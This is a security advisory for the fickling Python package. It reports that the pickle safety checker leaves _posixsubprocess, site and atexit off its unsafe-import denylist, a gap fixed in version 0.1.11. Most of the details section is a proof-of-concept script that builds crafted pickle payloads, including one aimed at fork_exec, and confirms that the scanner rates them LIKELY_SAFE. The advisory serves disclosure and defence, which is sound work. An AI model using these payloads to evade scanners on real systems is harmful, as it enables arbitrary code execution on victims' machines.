---
id: "ghsa-m6fh-58r7-x697"
title: "GHSA-m6fh-58r7-x697: Fickling safety checks can miss dangerous standard-library imports"
aliases:
  - "GHSA-m6fh-58r7-x697"
  - "CVE-2026-14534"
order: 79738796
ghsa:
  id: "GHSA-m6fh-58r7-x697"
  severity: "HIGH"
  published: "2026-12-03T02:37:49Z"
  modified: "2026-12-03T02:37:49Z"
  ecosystems:
    - "PyPI"
  packages:
    - "fickling"
  cwes:
    - "CWE-184"
---

# GHSA-m6fh-58r7-x697: Fickling safety checks can miss dangerous standard-library imports

| Field | Value |
| --- | --- |
| Advisory | GHSA-m6fh-58r7-x697 |
| Aliases | CVE-2026-14534 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:A/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-184](https://cwe.mitre.org/data/definitions/184.html) |
| Published | 2026-12-03T02:37:49Z |
| Modified | 2026-12-03T02:37:49Z |
| Reviewed by GitHub | 2026-12-03T02:37:49Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | fickling | introduced 0, fixed 0.1.11 |  |

## Details

### Analysis

The fix adds `_posixsubprocess`, `site` and `atexit` to the blocklist (https://github.com/trailofbits/fickling/commit/e8408615b63adf034f891f653692ab9b51f0f5af).

### Original report

_posixsubprocess, site, and atexit are missing from UNSAFE_IMPORTS in fickle.py. This shares the same root cause as CVE-2026-22607 and GHSA-5cxw-w2xg-2m8h.

_posixsubprocess.fork_exec:  C-level process spawner. check_safety() returns LIKELY_SAFE with 0 findings on 0.1.10.

OvertlyBadEvals skips them because they're in likely_safe_imports (stdlib). UnsafeImports doesn't catch them because they're not in the denylist. SETITEMS pattern defeats UnusedVariables.

PoC (tested against 0.1.10 from PyPI):

#!/usr/bin/env python3

import sys

from fickling.analysis import check_safety
from fickling.fickle import UNSAFE_IMPORTS, Pickled
import fickling.fickle as op


BYPASS_TARGETS = [
    {
        "module": "_posixsubprocess",
        "function": "fork_exec",
        "impact": "C-level fork/exec — spawns arbitrary child processes",
    },
    {
        "module": "site",
        "function": "execsitecustomize",
        "impact": "Executes arbitrary site customization code at interpreter startup",
    },
    {
        "module": "atexit",
        "function": "_run_exitfuncs",
        "impact": "Triggers all registered atexit callbacks",
    },
]


def build_payload(module: str, function: str) -> Pickled:
    return Pickled([
        op.Proto.create(4),
        op.ShortBinUnicode(module),
        op.ShortBinUnicode(function),
        op.StackGlobal(),
        op.ShortBinUnicode("/etc/passwd"),
        op.TupleOne(),
        op.Reduce(),
        op.Memoize(),
        op.EmptyDict(),
        op.ShortBinUnicode("init"),
        op.ShortBinUnicode("x"),
        op.SetItem(),
        op.Mark(),
        op.ShortBinUnicode("trace"),
        op.BinGet(0),
        op.SetItems(),
        op.Stop(),
    ])


def main():
    print(f"Fickling Safety Bypass PoC")
    print(f"UNSAFE_IMPORTS denylist size: {len(UNSAFE_IMPORTS)} modules")
    print(f"{'=' * 72}\n")

    all_passed = True

    for target in BYPASS_TARGETS:
        module = target["module"]
        function = target["function"]
        label = f"{module}.{function}"

        in_denylist = module in UNSAFE_IMPORTS
        pickled = build_payload(module, function)
        results = check_safety(pickled)

        bypassed = results.severity.name == "LIKELY_SAFE" and len(results.results) == 0

        print(f"Target: {label}")
        print(f"  In UNSAFE_IMPORTS: {in_denylist}")
        print(f"  check_safety():    {results.severity.name} ({len(results.results)} findings)")
        print(f"  Impact:            {target['impact']}")
        print(f"  Status:            {'BYPASS CONFIRMED' if bypassed else 'DETECTED'}")
        print()

        if not bypassed:
            all_passed = False

    print(f"{'=' * 72}")
    if all_passed:
        print(f"RESULT: {len(BYPASS_TARGETS)}/{len(BYPASS_TARGETS)} targets bypass check_safety()")
        print(f"        fickling.load() would execute all payloads after returning LIKELY_SAFE")
    else:
        print(f"RESULT: Some targets were detected. Check fickling version.")

    return 0 if all_passed else 1


if __name__ == "__main__":
    sys.exit(main())

## References

- WEB: <https://github.com/trailofbits/fickling/security/advisories/GHSA-m6fh-58r7-x697>
- WEB: <https://github.com/trailofbits/fickling/pull/272>
- WEB: <https://github.com/trailofbits/fickling/commit/e8408615b63adf034f891f653692ab9b51f0f5af>
- WEB: <https://github.com/pypa/advisory-database/blob/main/vulns/fickling/PYSEC-2026-2149.yaml>
- PACKAGE: <https://github.com/trailofbits/fickling>
- WEB: <https://github.com/trailofbits/fickling/releases/tag/v0.1.11>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/cve-2026-14534>
